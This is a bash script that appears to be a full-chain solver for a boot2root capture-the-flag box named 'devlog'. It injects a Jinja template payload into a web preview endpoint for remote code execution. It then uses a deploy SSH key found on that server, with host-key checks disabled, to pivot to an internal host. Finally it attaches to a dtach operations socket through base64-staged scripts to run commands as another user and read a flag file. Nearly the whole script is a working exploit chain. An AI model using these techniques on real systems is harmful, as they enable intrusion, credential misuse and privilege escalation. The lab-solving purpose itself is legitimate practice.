#!/bin/bash
# devlog boot2root full-chain solver. Re-grabs the rotating flag in a fresh window.
# Usage: ./devlog_solve.sh   (web target hardcoded; adjust ENTRY if relay IP differs)
set -u
ENTRY=http://10.100.20.102:8080/preview
KEY=/opt/deploy/notes_sync_ed25519
PIVOT=10.201.17.2

# --- SSTI RCE on entry (webapp). NOTE: cmd must contain no double-quotes. ---
rce(){
  local payload='{{ lipsum.__globals__["os"].popen("'"$1"'").read() }}'
  curl -s "$ENTRY" --data-urlencode "template=$payload" \
    | awk '/<pre>/{f=1} f{print} /<\/pre>/{f=0}' \
    | sed 's/<pre>//; s/<\/pre>//' \
    | sed 's/&#34;/"/g; s/&amp;/\&/g; s/&lt;/</g; s/&gt;/>/g; s/&#39;/'"'"'/g'
}
# --- run a command on pivot as devuser, proxied via entry's ssh (no double-quotes in $1) ---
pivot(){ rce "ssh -i $KEY -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=6 devuser@$PIVOT '$1'"; }
# --- run a command AS releng via the dtach ops.sock, return its stdout ---
relrun(){
  local B64REL B64FEED
  B64REL=$(printf '%s' "$1" | base64 -w0)
  B64FEED=$(printf '%s' 'printf "source /tmp/relcmd.sh\n" | script -qc "dtach -a /run/opsconsole/ops.sock" /dev/null >/dev/null 2>&1' | base64 -w0)
  pivot "echo $B64REL|base64 -d>/tmp/relcmd.sh; echo $B64FEED|base64 -d>/tmp/feed.sh" >/dev/null
  pivot "bash /tmp/feed.sh; sleep 1" >/dev/null
  pivot 'cat /tmp/rel.out 2>/dev/null'
}

echo "[*] SSTI id:"; rce 'id'
echo "[*] pivot id:"; pivot 'id'
echo "[*] FLAG:"
relrun 'cat /home/releng/flag.txt > /tmp/rel.out 2>&1; chmod 666 /tmp/rel.out'
